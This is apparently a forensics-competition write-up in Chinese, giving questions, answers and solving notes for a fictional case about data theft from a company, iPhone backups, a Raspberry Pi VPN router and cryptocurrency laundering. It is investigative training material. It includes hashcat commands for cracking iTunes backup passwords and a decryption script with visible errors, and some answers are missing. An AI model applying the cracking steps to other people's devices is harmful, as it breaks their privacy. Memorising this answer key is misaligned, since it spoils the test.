[填空题] 王景浩的计算机有多少个 '聚焦' 的搜索记録 (Spotlight Search) ? (以阿拉伯数字回答) (1分)
```

```
9
```

直接搜

![image-20231030163013764](./images/98.webp)

### 62

```
[单选题] 当用户设置了自动登录 (Auto Login) 后，王景浩计算机的操作系统会产生哪个档案? (2分)

A. manifest.plist

B. info.plist

C. PasswordPanel.strings

D. kcpassword
```

```
D
```

chatgpt做题法

![image-20231030163845596](./images/99.webp)

![image-20231030163901984](./images/100.webp)

### 63

```
[单选题] 王景浩计算机的登录密码 (Login Password) 是什么? (2分)

A. 1qa@WS3ed

B. 3ed$RF5tg

C. 5tg^YH7uj

D. 2ws$RF6yh
```

按上题 直接去找`kcpassword`文件 全局搜索

![image-20231030213948968](./images/101.webp)

但是这里打开是乱码 我们使用x-ways打开

![image-20231102210546170](./images/102.webp)

### 64

```
[单选题] 在王景浩的计算机里，他最后使用哪个电邮地址登录 'iCloud' 账号? (2分)

A. kinghoo0w0@gmail.com

B. wonghoo588@yahoo.com

C. kingho726@aol.com

D. kinghoo0w0@yahoo.com
```

```
D
```

![image-20231030183637429](./images/103.webp)

### 65

```
[多选题] 王景浩计算机里的手机备份 (iTunes Backup) 包含哪些iOS版本? (2分)

A. 12.5.6

B. 15.4

C. 15.5

D. 16.0.3
```

```
AC
```

![image-20231029215559511](./images/104.webp)

### 66

```
 [填空题] 王景浩曾经将一台 iPhone 6 连接他的计算机，请问它最后的连接时间是什么? (以时区UTC+8回答) (如答案为 2022-12-29 16:01:59，需回答 20221229160159) (2分)
```

```
20220819152402
```

在火眼中找蓝牙连接信息 在已配对中找到一个 但是是王景浩ios备份中的iPhone XR

![image-20231101083110279](./images/105.webp)

又在未配对中找到一个iPhone 对应的应该是iPhone 6的手机系统

![image-20231101083253910](./images/106.webp)

### 67

```
 [单选题] 苹果手机备份的密码 (iTunes Backup Encryption Password) 会记录在什么档案? (2分)

A. Info.plist

B. privacy.json

C. Manifest.plist

D. PasswordPanel.strings
```

```
C
```

算是一个积累吧 对四个文件都进行了全局搜索 B是找不到的 找C的时候 看了一眼路径 里面提到Backup备份文件夹 感觉就八九不离十了

![image-20231101084635973](./images/107.webp)

一共有两个这样的`Manifest.plist`文件 都是在Backup文件夹下的备份 将其提取出来 放在passwarekit中 竟然还能爆破密码

![image-20231101084840949](./images/108.webp)

### 68

```
[多选题] 以下哪种工具可以用作破解密码? (1分)

A. Passware

B. John The Ripper

C. HashCat

D. Password Recovery Toolkit
```

```
ABCD
```

都是老熟人 都可以爆破密码

### 69

```
[多选题] 通过 'hashcat' 破解 'iTunes Backup' 密码需要制订一个 'txt' 档案，若该备份的手机iOS版本是10以上，需要按照下列哪个提示字符 (String) 的数据去制订这个 'txt' 档案? (3分)

A. WPKY

B. ITER

C. SALT

D. DPIC

E. DPSL
```

```
ABCDE
```

找到一篇文章[使用hashcat恢复IOS/iPad备份密码](https://blog.changyy.org/2021/08/iphone-ios-itunes-backup-password-recovery-via-cracked.html) 里面有描述使用哪些字符去制定`txt`档案

![image-20231101091004341](./images/109.webp)

在这篇文章中也提到了在macos中ios备份的路径是`~/Library/Application Support/MobileSync/Backup/`

同时 还提供了使用hashcat恢复备份文件密码的具体办法 下个脚本提取出密码的hash值 [恢复ios备份文件密码脚本](https://github.com/philsmd/itunes_backup2hashcat) 在使用hashcat进行爆破

```
这里假设密码已知是四位数字 进行掩码爆破
hashcat -d 1 -m 14800 hash.txt -a 3 '?d?d?d?d' # ios10以上的版本 使用14800参数
hashcat -d 1 -m 14700 hash.txt -a 3 '?d?d?d?d' # ios9以前的版本 使用14700参数
```

### 70

```
[填空题] 王景浩采用了4位数字加密了他的iPhone XR的备份，分析它的密码是什么? (以阿拉伯数字回答) (3分)
```

```
2022
```

接上题 我们在这里使用passwarekit进行爆破密码即可

![image-20231101095020098](./images/110.webp)

### 71

```
[填空题] 最后一次连上王景浩计算机的3D打印机的IP 地址是什么? (不要输入答案中的 '.'，以阿拉伯数字回答) (2分)
```

```
1014140
```

在无线网络信息中找到3D打印机的记录

![image-20231101100520253](./images/111.webp)

再在浏览器历史记录中找`2022-10-20 16:28:06` 时间左右的访问记录 第一条网页没打开 那就是第二个出现的url

![image-20231101104822096](./images/112.png)

### 72

```
[填空题] 3D打印机最后一次在王景浩的计算机尝试打印的时间? (以时区UTC+8回答) (2分)
```

```
20221020162806
```

接上题

![image-20231101105034260](./images/113.webp)

### 73

```
[单选题] 最后一次经由王景浩计算机打印的3D图档案名字是什么? (2分)

A. CE3_balljoint_extender.gcode

B. um3-penguin-real-mini-keychain-merged-tpu.gcode

C. CE3_Prancer.gcode

D. CE3_2020-psu-atx-mount.gcode
```

```
D
```

直接全局搜索了 找最后访问的时间最晚的 就是`CE3_2020-psu-atx-mount.gcode`

![image-20231101105624963](./images/114.webp)

### 74

```
[单选题] 王景浩计算机的Safari浏览器的默认搜索引擎 (Default Search Engine) 是什么? (2分)

A. 百度

B. 谷歌

C. 360

D. Safari
```

```
B
```

大部分搜索记录都是谷歌

### 75

```
[单选题] 分析王景浩计算机的数据，王景浩的比特币钱包 (Bitcoin Wallet) 地址是什么? (2分)

A. bc1quw… ...zpzjzt

B. bc1qm… ...5f7n9g

C. bc1q79… ...h4sq52

D. bc1qsl… ...je7hkk
```

```
A
```

在MacMail的附件中 找到一张收款码

![image-20231101111000265](./images/115.webp)

### 76

```
[单选题] AGC公司员工 'Carson' 有一个由公司发给他的电邮账户，分析王景浩的计算机数据并找出 'Carson' 的电邮账户密码。 (2分)

A. AGC2020@pw

B. AGC2012@PW

C. AGC2020@hkg

D. AGC2021@PW
```

```
A
```

其实在AGC的计算机中已经可以分析出来了

![image-20231101112522061](./images/116.webp)

![image-20231101112532099](./images/117.webp)

### 77

```
[填空题] 王景浩曾经冒充AGC公司员工 'Carson' 发送电邮给AGC 客户，这封电邮的 'Message-ID' 是什么? 回答它的首８位数值。(以大写英文和阿拉伯数字回答，如 4GEF90GD) (2分)
```

```
004001D8
```

在邮箱中其实能找到两封符合要求的邮件 但是查看十六进制 发现两封的message-id其实是一样的

![image-20231101113203050](./images/118.png)

![image-20231101113217642](./images/119.png)

### 78

```
[多选题] 王景浩采用计算机里的哪种工具进入和盗取AGC公司的数据? (2分)

A. Teamviewer

B. OpenVPN

C. Remote Desktop Manager

D. Tor Browser
```

```
ABC
```

![image-20231101123042186](./images/120.webp)

![image-20231101123051372](./images/121.webp)

![image-20231101123109123](./images/122.png)

ABC三种软件计算机中都有 都是用来远程连接的 而王景浩是通过远程连接来入侵AGC公司的计算机的 所以三个都是 D洋葱浏览器是暗网浏览器 但是不会设计入侵外部计算机

### 79

```
[多选题] 王景浩在AGC公司盗取了下列什么类型的档案? (2分)

A. ost

B. xlsx

C. jpg

D. docx
```

```
AB
```

![image-20231101123706821](./images/123.webp)

### 80

```
[填空题] 王景浩的计算机于2022年9月29日曾经接上一个虚拟专用网络 (Virtual Private Network - VPN)，这个VPN的IP地址是什么? (不要输入答案中的 '.'，以阿拉伯数字回答) (2分)
```

```
61238217108
```

接78题 王景浩是使用Openvpn伪造ip来进行入侵AGC计算机 那么AGC计算机上显示的远程桌面的客户端地址就是王景浩计算机连上的vpn的ip

![](./images/123.webp)

### 81

```
[填空题] 装置 '「KingHoo」的iPhone' 的蓝牙媒体访问控制地址 (MAC Address) 是什么? (不要输入答案中的 '：' 或 '-' ，以大写英文及阿拉伯数字回答) (1分)
```

![image-20231101213323717](./images/124.webp)

### 82

```
[单选题] 王景浩何时将 '小宝' 加为iPhone XR的手机联络人 (Contact) ? (以时区UTC +8回答) (1分)

A. 2022年07月14日

B. 2022年07月15日

C. 2022年07月16日

D. 2022年07月17日

E. 2022年07月18日
```

```
A
```

![image-20231101213424803](./images/125.webp)

### 83

```
[单选题] 王景浩的iPhone XR显示他的汇丰银行户口于2022年9月19日收到多少存款? (1分)

A. HKD298.8

B. HKD344.7

C. HKD396

D. HKD543

E. HKD465.1
```

```
B
```

![image-20231101213457664](./images/126.webp)

### 84

```
[单选题] 王景浩的iPhone XR没有收藏 (Bookmark) 哪家音响品牌的网页? (1分)

A. KEF

B. EDIFIER

C. BOSE

D. YAMAHA

E. Bowers & Wilkins
```

```
D
```

![image-20231101213530700](./images/127.webp)

### 85

```
[单选题] 王景浩的iPhone XR手机记录了他曾于2022年8月26日试飞无人机， 当天试飞的地点在哪里? (2分)

A. 大埔海滨

B. 启德

C. 数码港

D. 西环

E. 将军澳
```

```
D
```

学到一点 无人机的文件夹在`AppDomain-com.dji.golite`中 将这个文件夹提取出来 放到物联取证大师中分析一下 找到2022年8月26日的飞行记录

![image-20231102170934427](./images/128.webp)

可以看到这天飞行的大致经纬度 是`114.119986E 22.281744N` 直接在地图上进行搜索 发现靠近西环

![image-20231102171356197](./images/129.webp)

### 86

```
[单选题] 王景浩于2022年8月26日试飞无人机的总飞行时间 (Total Flight Time) 多久? (2分)

A. 6分58秒

B. 8分10秒

C. 9分6秒

D. 11分1秒

E. 15分33秒
```

在物联取证大师处找到时间线 框选出8月26日主要的飞行时间段 在查看图表 从图表中看到8月26日总飞行时间差不多在9分钟左右(注意这个飞行时间是飞起来的时间 没飞起来不算 所以要看横轴以上的时间)

![image-20231102182816940](./images/130.webp)

### 87

```
[多选题] 王景浩用 iPhone XR 拍了一张照片'IMG_0012.HEIC'，那照片什么地方曾被修改? (3分)

A. 拍摄时间

B. 经纬度

C. 时区

D. 档案名称

E. 拍摄装备
```

```
AB
```

首先在火眼中找到目标照片 查看照片属性 发现其和在火眼中看到的日期不一样

![image-20231102195620780](./images/131.webp)

### 88

```
[填空题] 承上题，那张照片修改后的经纬度是什么? (不要输入答案中的 '.'，将经纬度合并回答。 如 22.2846135 114.1739116，需回答 2228461351141739116) (3分)
```

## 王景浩SD卡

### 96

```
[填空题] 王景浩 SD 记忆卡 (SD Memory Card) 的储存容量有多少个字节 (Byte) ? (以阿拉伯数字回答) (1分)
```

```
8004304896
```

![image-20231102210928935](./images/132.webp)

### 97

```
[单选题] 检视记忆卡上硬盘分区表 (Partition Table) 资讯，记忆卡共有多少个分区 (Partition) ? (1分)
A. 1
B. 2
C. 3
D. 4
E. 0
```

```
B
```

![image-20231102202327557](./images/133.webp)

### 98

```
[单选题] 检视记忆卡上硬盘分区表资讯，第二个分区的分区代码 (Partition Code) 是什么? (1分)
A. 07
B. AF
C. 0C
D. 2B
E. 01
```

```
A
```

![image-20231103160858363](./images/134.webp)

### 99

```
[多选题] 记忆卡的档案不能被读取，记忆卡受损的原因包括? (2分)
A. 目录项结构 (Directory Entry) 受损
B. 启动扇区表 (Master Boot Record) 受损
C. 文件分配表 (File Allocation Table - FAT) 受损
D. 引导扇区 (Boot Sector) 受损
E. 以上各项皆是
```

```
AB
```

还是使用x-ways挂载磁盘进行分析打开分区1进行查看 发现很多文件都产生了USBc坏道

```
USBC坏道是指USB存储设备中出现的坏道，这些坏道可能会导致数据无法读取或写入。USBC坏道的原因可能包括设备老化、频繁插拔、电压不稳定等。解决USBC坏道的方法包括使用磁盘检测工具扫描和修复坏道、更换USB存储设备等。
```

![image-20231103161851518](./images/135.webp)

但是引导扇区和FAT是没有损坏的 所以选择AB

### 100

```
[填空题] 承上题，通过分析及手动恢复还原，记忆卡里有多少个出錯的情况出现? (以阿拉伯数字回答) (3分)
```

```
8
```

查看出现USBc坏道的部分即可

### 101

```
[多选题] 记忆卡第一个文件系统 (File System) 中有一个图片档案，它的SHA-256哈希值是 ‘F7E003781456D2E01CFE0EB46988D5BB433ADF9841164BBB90BAC67C0C9B21AF’。该档案显示了哪些影像? (2分)
A. 人
B. 山
C. 汽车
D. 交通灯
E. 天空
```

```
BE
```

计算全部图片的哈希在找到目标哈希值对应的图片即可

![image-20231103184143849](./images/136.webp)

### 102

```
[单选题] 检视记忆卡的数据，在2022年10月9日约中午12时5分至12时15分之间的录像 (Video) 中，曾经出现哪一个IP地址? (2分)
A. 61.238.217.108
B. 155.137.190.123
C. 192.168.1.66
D. 185.200.100.242
E. 213.104.156.111
```

```
D
```

![image-20231103184348582](./images/137.webp)

### 103

```
[填空题] 恢复还原后的记忆卡中，第二个文件系统显示有多少个空闲簇 (Free Cluster)? (以阿拉伯数字回答) (2分)
```

### 104

```
[填空题] 记忆卡第一个文件系统中有一个视频档，它的SHA-256哈希值是 ‘847E1E5FEF64B49C8D689DC3537D619B87666619A7C1EF0CC821153641847C19’，这个视频的档数据存在文件系统 (File System) 的最后的簇号 (Last Cluster Number) 是什么? (以阿拉伯数字回答) (2分)
```

### 105

```
[单选题] 尝试分析记忆卡数据結構受损的原因，通过合适的方法把数据恢复到原本没有出错的状况，记忆卡的SHA-256哈希值是什么？ (3分)
A. E63DF0… …8627D3
B. 3FD99E… …17B6DE
C. 3BADAA… …666A8F
D. BBB211… …E00710
E. AA9E81… …2C04FE
```

## 王景浩记忆棒

### 17

```
[单选题] 王景浩的USB记忆棒里有一个 ‘Data’ 文件夹 (Folder)，它存有哪一种类型的密钥文件? (1分)
A. pem
B. cer
C. crt
D. key
E. 以上皆非
```

```
A
```

是rsa的 所以是pem类型的密钥文件

![image-20231108094608718](./images/138.webp)

### 18

```
[多选题] 承上题，‘Data’ 文件夹里有一个被加密了的档案，它是被哪一种加密方法加密? (2分)
A. Symmetric
B. PGP
C. Twofish
D. RSA
E. Triple DES
```

```
AD
```

在`King_Ho_USB.E01/KingH00/Data/Notes`有有关加密解密算法和密钥的文件 使用了rsa和Fernet(就是对称加密算法，即`Symmetric`)

![image-20231108094934408](./images/139.webp)

![image-20231108094948839](./images/140.webp)

![image-20231108095006568](./images/141.webp)

### 19

```
[单选题] 尝试将档案解密，该档案属于哪一个类型 (File type)? (2分)
A. exe
B. ods
C. rtf
D. sql
E. 以上皆非
```

```
D
```

参考上面的Decryption写一个解密脚本

是仿照这个师傅写的 [22美亚杯团体赛](https://blog.csdn.net/WXjzcccc/article/details/128175094?ops_request_misc=%257B%2522request%255Fid%2522%253A%2522169940809816800185819605%2522%252C%2522scm%2522%253A%252220140713.130102334..%2522%257D&request_id=169940809816800185819605&biz_id=0&utm_medium=distribute.pc_search_result.none-task-blog-2~all~baidu_landing_v2~default-4-128175094-null-null.142%5Ev96%5Epc_search_result_base9&utm_term=2022%E5%B9%B4%E7%BE%8E%E4%BA%9A%E6%9D%AF%E5%9B%A2%E4%BD%93%E8%B5%9B&spm=1018.2226.3001.4187)

```
import rsa
from cryptography import Fernet

with open('P1','rb') as f1:
    a = f1.read()
    k = rsa.PrivateKey.load_pkcs1(a)
with open("minecraft.exe","rb") as ef:
    V2 = ef.read(128)
    V3 = ef.read()
decrypted_key = rsa.decrypt(V2,K)
cipher = Fernet(decrypted_key)
decrypted_file=cipher.decrypt(V3)
with open("decrypted_file.txt","wb") as fw:
    fw.write(decrypted_file)
```

运行解密 打开是一个sql备份文件

![image-20231108100958476](./images/142.webp)

### 20

```
[多选题] 承上题，找出以下哪一个名字出现在该档案里? (3分)
A. Armand To
B. Adam Smasher
C. Beverly Kot
D. Huma Chan
E. 以上皆非
```

```
AC
```

![image-20231108101015809](./images/143.webp)

![image-20231108101031803](./images/144.webp)

## 朗尼草莓计算机

草莓计算机只有一个bin 只能手搓

### 89

```
[单选题] 朗尼草莓 (Raspberry) 计算机操作系统的主机名称 (hostname) 是什么? (1分)
A. OpenWrt
B. admin
C. root
D. AsusRt
E. DDwrt
```

```
A
```

在upper\etc\config中 找到system文件

![image-20231103190543616](./images/145.webp)

### 90

```
[多选题] 以下哪项对于朗尼草莓计算机操作系统的描述是正确的? (2分)
A. LAN地址是 192.168.1.24
B. 提供点对点隧道协议 (Point-to-Point Tunneling Protocol - PPTP) VPN服务
C. WIFI登录密码为’OpenWrt’
D. 提供网络时间协议 (NTP) 服务
E. 时区设置相等于UTC+8
```

```
AE
```

C选项 在\upper\etc\config\wireless 密码是59814785

![image-20231103191712494](./images/146.webp)

A选项 在\upper\etc\config\network ip地址是192.168.1.24

![image-20231103191938929](./images/147.png)

B选项 不是用的p2p服务 是ssl服务

![image-20231103192010345](./images/148.webp)

E和B选项也在\upper\etc\config\system HKT-8就是UTC+8 有ntp服务 但是没开启

![image-20231103192244599](./images/149.webp)

![image-20231103192404097](./images/150.png)

### 91

```
[多选题] 承上题，‘VPN’ 服务器的IP地址及端口 (Port) 是什么? (2分)
A. IP地址 61.238.217.108
B. IP地址 192.168.8.1
C. IP地址 103.10.12.106
D. 端口 33248
E. 端口 1194
F. 端口 1701
```

```
AE
```

查看openvpn的配置 在\upper\etc\openvpn\jpVPN.auth中

![image-20231103193804418](./images/151.png)

### 92

```
[填空题] 朗尼草莓计算机操作系统设定了一个档案来储存系统的 ‘log_file’ ，档案名称是什么? (不要输入 ‘.’，以大写英文及阿拉伯数字回答。如 Cat10.jpg，需回答CAT10JPG) (2分)
```

```
SYSlog
```

还是查看刚刚的系统配置文件

![image-20231103194321411](./images/152.png)

### 93

```
[单选题] 承上题，检视上述的档案，当中有几个IP地址曾经成功登录这个系统的 ‘VPN’ 服务? (3分)
A. 1
B. 2
C. 3
D. 4
E. 0
```

```
B
```

直接导出刚刚的`SYSlog` 放到notepad++中进行分析 搜索`password auth succeeded`

![image-20231103195136417](./images/153.webp)

![image-20231103195205861](./images/154.webp)

### 94

```
[单选题] 承上题，检视上述的档案，当中有几个IP地址曾经尝试以 ‘root’ 登入装置但因密码错误而不成功? (2分)
A. 2
B. 4
C. 5
D. 6
E. 8
```

```
D
```

![image-20231103195406410](./images/155.webp)

![image-20231103195458526](./images/156.webp)

![image-20231103195536511](./images/157.webp)

![image-20231103195554632](./images/158.webp)

![image-20231103195608632](./images/159.webp)

![image-20231103195814364](./images/160.webp)

### 95

```
[填空题] 根据装置的过往记录，‘log_file’ 是设在 ‘usr/rooney/’ 的哪个已被删除的子文件夹里 (Sub Directory)? (以大写英文回答) (3分)
```

```
RECORD
```

![image-20231103200047231](./images/161.webp)

这个路径在刚刚92题已经知道了

## 朗尼计算机+手机

### 106

```
[单选题] 朗尼的计算机有什么软件可以创建比特币钱包 (Bitcoin Wallet)? (1分)
A. MetaMask
B. Electrum
C. Trezor
D. 以上皆非
```

```
B
```

![image-20231103201143392](./images/162.webp)

### 107

```
[填空题] 朗尼通过比特币替王景浩清洗黑钱，分析朗尼的计算机及手机，朗尼收取王景浩黑钱的比特币地址 (Bitcoin Address) 是什么? (以大写英文及阿拉伯数字回答) (1分)
```

```
bc1q0r0l3lh63wy865cd560kn3uhjqrwggvty4zj8n
```

![image-20231103201334458](./images/163.webp)

### 108

```
[单选题] 朗尼收取王景浩多少比特币作为清洗黑钱的费用? (1分)
A. 1%
B. 4%
C. 7%
D. 10%
E. 15%
```

```
D
```

查看聊天记录可得

![image-20231103212048710](./images/164.webp)

### 109

```
[单选题] 朗尼的计算机里有一个没被加密的比特币钱包，它的回复种子 (Recovery Seed) 不包含哪一个英文字? (1分)
A. oppose
B. area
C. twice
D. roast
```

```
D
```

![image-20231103202237981](./images/165.webp)

### 110

```
[单选题] 朗尼的计算机里有多少个加密了 (Encrypted) 的比特币钱包? (1分)
A. 1
B. 2
C. 3
D. 4
E. 5
```

```
E
```

![image-20231103202303277](./images/166.webp)

### 111

```
[单选题] 朗尼将加密了的比特币钱包的密码存在他计算机的一个档案里，这个档案的副档名是什么? (以大写英文及阿拉伯数字回答) (3分)
A. DMG
B. PDF
C. ASD
D. ZIP
E. PNG
```

```
C
```

一个一个搜 找到asd的时候 找到一个`儲存自動回復文件1.asd` 将其提取出来 将后缀名改为.doc 看到密码

![image-20231103204003350](./images/167.png)

### 112

```
[单选题] 朗尼在手机里有一个加密了的比特币钱包，他采用什么应用程序把该钱包里的黑钱转换成另一种加密货币? (2分)
A. Safepal
B. Metamask
C. Changelly
D. Opensea
```

```
C
```

在手机中找到一张图片

![image-20231103212358756](./images/168.webp)

### 113

```
[单选题] 承上题，这次转换加密货币的日期和时间是什么? (以时区UTC+8回答) (2分)
A. 2022-10-07 10:29时
B. 2022-10-07 11:06时
C. 2022-10-07 11:07时
D. 2022-10-07 13:54时
```

```
D
```

要找交易完成的时间 也是找到图片

![image-20231103212532558](./images/169.webp)

### 114

```
[单选题]朗尼在计算机里采用什么浏览器 (Browser) 及在什么日期时间在他的计算机安装 ‘MetaMask’ ? (以时区UTC+8回答) (1分)
A. Chrome 2022-08-25 12:35时
B. Chrome 2022-10-07 14:29时
C. Firefox 2022-08-25 12:35时
D. Firefox 2022-10-07 14:29时
```

```
C
```

朗尼计算机中没有火狐浏览器只有谷歌浏览器

![image-20231104212545340](./images/170.webp)

搜索可得 MetaMask在谷歌浏览器中是一款插件

![image-20231104212429418](./images/171.webp)

在谷歌浏览器中查找历史记录 可以看到安装时间是8-25 12:35

### 115

```
[单选题] 朗尼在计算机里所创建的非同质化通证 (Non-Fungible Token - NFT) 使用哪一个种区块链 (Blockchain) 技术? (1分)
A. Ethereum
B. Polygon
C. Solana
D. Arbitrum
E. Klaytn
```

```
A
```

在截图中可以看到 使用的区块链技术是Ethereum

![image-20231104212616900](./images/172.webp)

### 116

```
[单选题] 朗尼在什么日期时间把计算机中创建的非同质化通证 (NFT) 放售? (以时区UTC+8回答) (2分)
A. 2022-10-07 14:47时
B. 2022-10-07 14:49时
C. 2022-10-07 14:52时
D. 2022-10-07 14:54时
```

```
B
```

我们知道朗尼是在计算机的谷歌浏览器上使用opensea网站进行虚拟币交易的 直接找历史记录

![image-20231104213257552](./images/173.webp)

### 117

```
[多选题] 朗尼的手机里，有什么应用程序与将黑钱 (比特币) 转换成另一加密货币的地址有关? (2分)
A. Metamask
B. Opensea
C. Safepal
D. YouTube
```

```
B
```

图片中显示的网址上是opensea

![image-20231103212623956](./images/174.webp)

### 118

```
[单选题] 朗尼的手机里，于2022-10-07，15:07时至15:08时做过什么动作? (以时区UTC+8回答) (2分)
A. 登录 ‘Metamask’
B. 登录 ‘Opensea’
C. 屏幕截图 (Screen Capture)
D. 登录 ‘YouTube’
```

在时间线中进行过滤 最后只能看到Screenshot的记录

![image-20231104204644074](./images/175.webp)

### 119

```
[多选题] 承上题，从这个动作中能找到什么资讯? (1分)
A. Opensea.io
B. Ethereum Main Network
C. Your purchase is complete
D. Subtotal = 0.0253 ETH
E. Good Luck
```

```
ABCD
```

118是屏幕截图 预览看到是一张交易记录截图 内容包含ABCD

![image-20231104205208451](./images/176.webp)

### 120

```
[填空题] 在朗尼的计算机旁找到 ‘MetaMask’ 的密码是 ‘opensea741’，找出朗尼计算机里的 ‘MetaMask’ 中有多少加密货币余额? (不要输入 ‘.’，以阿拉伯数字回答，如 0.137 需回答 0137) (2分)
```

```
00247
```

需要仿真计算机 由114题得知 MetaMask是下载在朗尼计算机谷歌浏览器中的一款插件

![image-20231106150026267](./images/177.webp)

输入密码登陆

![image-20231106150058013](./images/178.webp)

### 121

```
[填空题] 朗尼的计算机曾用什么电邮地址登录电邮帐号? (不要输入答案中的 ‘@’ 及 ‘.’，以大写英文及阿拉伯数字回答，如 name@mail.com，需回答 NAMEMAILCOM) (1分)
```

```
ROONEYCHAN19830801GMAILCOM
```

![image-20231104213701497](./images/179.webp)

### 122

```
[填空题] 什么电邮账号曾接收过上述电邮地址发送的电邮？（不要输入答案中的 ‘@’ 及 ‘.’，以大写英文及阿拉伯数字回答，如 name@mail.com，需回答 NAMEMAILCOM） (1分)
```

```
KINGHOO0W0GMAILCOM
```

![image-20231106172351529](./images/180.webp)

### 123

```
[多选题]承上题，上述的电邮附件包含哪些类型的档案? (3分)
A. pdf
B. doc
C. png
D. txt
E. jpg
```

```
DE
```

这个附件是`Recovery seed.zip` 直接导出 解压之后是两个文件

![image-20231106160731052](./images/181.webp)

![image-20231106160720207](./images/182.webp)

但是解压出来的两个文件和压缩包的大小并不匹配 使用winrar进行修复 再次进行解压 发现还有一个jpg文件

![image-20231106160953127](./images/183.webp)

### 124

```
[填空题] 上述电邮附件里的文件，被遮蔽的英文单字是什么? (以大写英文回答) (3分)
```

```
teach
```

倒数三四位看起来是ea

![image-20231106165447595](./images/184.webp)

在仿真起 在计算机中找到字典`C:\Program Files(x86)\Electrum\electrum\wordlist` 搜索each 发现只有`beach`和`teach`

分别尝试使用这两个种子去恢复钱包

### 125

```
[填空题]根据上述电邮附件里找到的回复种子 (Recovery Seed)，计算朗尼在 ‘MetaMask’ 使用的以太币 (Ethereum) 地址。 (提示： BIP-44 derivation path = m/44’/60’/0’/0/0) (以大写英文及阿拉伯数字回答) (3分)
```

```
0X2AAEAB9592B7A9CE6355ED19D048F86F5EA5D819
```

这题其实直接使用第120题给的MetaMask插件登陆密码 就可以看到使用的以太币地址

![image-20231106180402995](./images/185.webp)

### 1.

```
[填空题]在朗尼手机于2022年9月30日的 'WhatsApp' 对话里，有一段音讯 (Voice Message) 提到王景浩会给朗尼现金多少作为租用 'VPN' 的租金? (以阿拉伯数字回答) (3分)
```

```
3000
```

![image-20231104214323475](./images/186.webp)

这是一段逆向音频 找个在线网站逆回来就好了

### 126.

```
[单选题]在2022年9月28日18时51分 (UTC+8)，朗尼曾经在手机用WhatsApp与王景浩对话，语句 [有灯，风扇经常在转]，回复这句话的相关语句是什么? (1分)
A. 你有推介吗?

B. 我之前放在你家的机械运作正常吗?

C. 有灯号风扇有转动?

D. 帅吗?
```

```
C
```

![image-20231104214547175](./images/187.webp)

### 127.

```
[单选题]朗尼通过手机相约王景浩于10月15日到哪一个地区食晚饭? (1分)
A. 荃湾

B. 湾仔

C. 九龙城

D. 九龙塘
```

```
A
```

![image-20231105112317657](./images/188.webp)

### 128.

```
[填空题]朗尼手机的 'WhatsApp' 号码是什么? ( 号码 ) @s.whatsapp.net? (以阿拉伯数字回答) 85259814785(1分)
```

```
85259814785
```

![image-20231104214247695](./images/189.webp)

### 129.

```
[多选题]朗尼的手机曾连接以下哪一个WIFI网络? (2分)
A. taiiphone

B. rooneyhome

C. Function Room

D. TP-Link
```

```
AC
```

![image-20231104214654844](./images/190.webp)

### 130.

```
[单选题]朗尼的手机曾连接WIFI [SSID: faifai], 它的登录密码是什么 ? (2分)
A. abcd5678

B. aaaa0000

C. rooney111

D. rdfu1234
```

```
D
```

![image-20231104214708180](./images/191.webp)
